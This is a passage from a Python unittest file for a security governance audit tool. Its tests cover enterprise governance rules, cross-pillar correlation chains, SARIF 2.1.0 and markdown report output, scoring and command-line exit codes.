        cfg["assurance"]["days_since_pentest"] = 400
        self.assertIn("EGOV-018", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_018_pass_current_vendor_and_pentest(self) -> None:
        self.assertNotIn("EGOV-018", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-019
    def test_egov_019_fail_bot_direct_push_main(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["automation_tokens"][0]["direct_push_main"] = True
        self.assertIn("EGOV-019", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_019_pass_scoped_pr_only_bot(self) -> None:
        self.assertNotIn("EGOV-019", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-020
    def test_egov_020_fail_critical_sla_exceeds_24h(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["executive_reporting"]["critical_mttr_sla_hours"] = 48
        self.assertIn("EGOV-020", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_020_pass_sla_and_board_scorecard(self) -> None:
        self.assertNotIn("EGOV-020", _rule_ids(audit_enterprise_governance(self.hardened)))

    def test_egov_008_rejects_waiver_duration_over_30_days(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["policy_waivers"][0]["created_on"] = "2026-11-01"
        cfg["policy_waivers"][0]["expires_on"] = "2026-12-20"
        self.assertIn("EGOV-008", _rule_ids(audit_enterprise_governance(cfg, reference_date="2026-12-10")))


class TestCrossPillarCorrelationAndGateCLI(unittest.TestCase):
    """27 unit tests covering TDE-X01..TDE-X05, SARIF 2.1.0, determinism, and CLI."""

    def test_correlation_catalog_has_5_chains(self) -> None:
        self.assertEqual(len(CORRELATION_SPECS), 5)
        self.assertEqual([c.chain_id for c in CORRELATION_SPECS], ["TDE-X01", "TDE-X02", "TDE-X03", "TDE-X04", "TDE-X05"])

    def test_tde_x01_triggers_when_left_and_right_present(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "TFSC-005"}, {"rule_id": "EGOV-006"}])
        self.assertIn("TDE-X01", {c.rule_id for c in chains})

    def test_tde_x01_does_not_trigger_single_side(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "TFSC-005"}])
        self.assertNotIn("TDE-X01", {c.rule_id for c in chains})

    def test_tde_x02_triggers_on_state_and_dangling_dns(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "TFSC-010"}, {"rule_id": "ZDNS-010"}])
        self.assertIn("TDE-X02", {c.rule_id for c in chains})

    def test_tde_x02_does_not_trigger_single_side(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "ZDNS-010"}])
        self.assertNotIn("TDE-X02", {c.rule_id for c in chains})

    def test_tde_x03_triggers_on_bgp_rov_and_missing_mfa(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "ZDNS-015"}, {"rule_id": "EGOV-003"}])
        self.assertIn("TDE-X03", {c.rule_id for c in chains})

    def test_tde_x03_does_not_trigger_single_side(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "ZDNS-015"}])
        self.assertNotIn("TDE-X03", {c.rule_id for c in chains})

    def test_tde_x04_triggers_on_local_exec_and_unpinned_action(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "TFSC-011"}, {"rule_id": "EGOV-010"}])
        self.assertIn("TDE-X04", {c.rule_id for c in chains})

    def test_tde_x04_does_not_trigger_single_side(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "TFSC-011"}])
        self.assertNotIn("TDE-X04", {c.rule_id for c in chains})

    def test_tde_x05_triggers_on_shadow_repos_and_local_state(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "EGOV-013"}, {"rule_id": "TFSC-007"}])
        self.assertIn("TDE-X05", {c.rule_id for c in chains})

    def test_tde_x05_does_not_trigger_single_side(self) -> None:
        chains = evaluate_cross_pillar_correlations([{"rule_id": "EGOV-013"}])
        self.assertNotIn("TDE-X05", {c.rule_id for c in chains})

    def test_unified_hardened_bundle_scores_100(self) -> None:
        report = run_unified_audit(build_demo_hardened_bundle())
        self.assertEqual(report["summary"]["total_rules_evaluated"], 65)
        self.assertEqual(report["summary"]["total_findings"], 0)
        self.assertEqual(report["summary"]["correlated_chains_triggered"], 0)
        self.assertEqual(report["summary"]["crown_governance_score"], 100)

    def test_unified_vulnerable_bundle_triggers_all_65_rules(self) -> None:
        report = run_unified_audit(build_demo_vulnerable_bundle())
        ids = _rule_ids(report)
        self.assertEqual(report["summary"]["correlated_chains_triggered"], 5)
        self.assertEqual(len(ids), 65)
        self.assertEqual(report["summary"]["crown_governance_score"], 0)

    def test_deterministic_evidence_digest_reproducible(self) -> None:
        r1 = run_unified_audit(build_demo_vulnerable_bundle())
        r2 = run_unified_audit(build_demo_vulnerable_bundle())
        self.assertEqual(r1["summary"]["evidence_digest_sha256"], r2["summary"]["evidence_digest_sha256"])
        self.assertEqual(len(r1["summary"]["evidence_digest_sha256"]), 64)

    def test_sarif_2_1_0_schema_structure(self) -> None:
        report = run_unified_audit(build_demo_vulnerable_bundle())
        sarif = build_sarif_report(report)
        self.assertEqual(sarif["$schema"], SARIF_SCHEMA_URI)
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"]), 1)
        driver = sarif["runs"][0]["tool"]["driver"]
        self.assertEqual(len(driver["rules"]), 65)
        self.assertEqual(len(sarif["runs"][0]["results"]), report["summary"]["total_findings"])

    def test_sarif_results_have_fingerprints_and_locations(self) -> None:
        report = run_unified_audit(build_demo_vulnerable_bundle())
        sarif = build_sarif_report(report)
        first = sarif["runs"][0]["results"][0]
        self.assertIn("ruleId", first)
        self.assertIn("partialFingerprints", first)
        self.assertIn("primaryLocationLineHash", first["partialFingerprints"])
        self.assertGreaterEqual(first["locations"][0]["physicalLocation"]["region"]["startLine"], 1)

    def test_markdown_renderer_contains_ecosystem_and_score(self) -> None:
        report = run_unified_audit(build_demo_vulnerable_bundle())
        md = render_markdown_report(report)
        self.assertIn("LS-100", md)
        self.assertIn("LS-101", md)
        self.assertIn("LS-102", md)
        self.assertIn("TDE-X01", md)

    def test_should_fail_gate_threshold_matrix(self) -> None:
        medium_only = {"findings": [{"severity": "MEDIUM"}]}
        self.assertFalse(should_fail_gate(medium_only, "critical"))
        self.assertFalse(should_fail_gate(medium_only, "high"))
        self.assertTrue(should_fail_gate(medium_only, "medium"))
        self.assertFalse(should_fail_gate(medium_only, "none"))

    def test_cli_demo_hardened_exits_zero(self) -> None:
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = cli_main(["--demo-hardened", "--format", "json", "--fail-on", "medium"])
        self.assertEqual(rc, 0)
        parsed = json.loads(buf.getvalue())
        self.assertEqual(parsed["summary"]["crown_governance_score"], 100)

    def test_cli_demo_vulnerable_exits_two_on_high(self) -> None:
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = cli_main(["--demo-vulnerable", "--format", "sarif", "--fail-on", "high"])
        self.assertEqual(rc, 2)
        parsed = json.loads(buf.getvalue())
        self.assertEqual(parsed["version"], "2.1.0")

    def test_cli_demo_vulnerable_exits_zero_on_none(self) -> None:
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = cli_main(["--demo-vulnerable", "--format", "markdown", "--fail-on", "none"])
        self.assertEqual(rc, 0)
        self.assertIn("Book182 Crown Governance Gate Report", buf.getvalue())

    def test_cli_input_file_and_output_file(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            in_path = Path(td) / "bundle.json"
            out_path = Path(td) / "out.sarif"
            in_path.write_text(json.dumps(build_demo_hardened_bundle()), encoding="utf-8")
            rc = cli_main(["--input", str(in_path), "--format", "sarif", "--output", str(out_path)])
            self.assertEqual(rc, 0)
            sarif = json.loads(out_path.read_text(encoding="utf-8"))
            self.assertEqual(sarif["runs"][0]["results"], [])

    def test_cli_missing_input_file_exits_one(self) -> None:
        err = io.StringIO()
        with patch("sys.stderr", err):
            rc = cli_main(["--input", "/nonexistent/path/book182_missing.json"])
        self.assertEqual(rc, 1)
        self.assertIn("ERROR", err.getvalue())

    def test_cli_invalid_json_exits_one(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            bad_path = Path(td) / "bad.json"
            bad_path.write_text("{not-valid-json", encoding="utf-8")
            err = io.StringIO()
            with patch("sys.stderr", err):
                rc = cli_main(["--input", str(bad_path)])
            self.assertEqual(rc, 1)

    def test_hardened_sarif_has_65_rule_definitions_zero_results(self) -> None:
        report = run_unified_audit(build_demo_hardened_bundle())
        sarif = build_sarif_report(report)
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 65)
        self.assertEqual(len(sarif["runs"][0]["results"]), 0)

    def test_hardened_markdown_declares_zero_findings(self) -> None:
        report = run_unified_audit(build_demo_hardened_bundle())
        md = render_markdown_report(report)
        self.assertIn("All 65 deterministic governance controls passed with zero findings.", md)

    def test_score_degrades_monotonically_with_findings(self) -> None:
        h = build_demo_hardened_bundle()
        h["terraform"]["required_version"] = ">= 1.0"
        r_one = run_unified_audit(h)
        h["governance"]["identity"]["admin_fido2_hardware_mfa"] = False
        r_two = run_unified_audit(h)
        self.assertGreater(100, r_one["summary"]["crown_governance_score"])
        self.assertGreater(r_one["summary"]["crown_governance_score"], r_two["summary"]["crown_governance_score"])


if __name__ == "__main__":
    unittest.main()
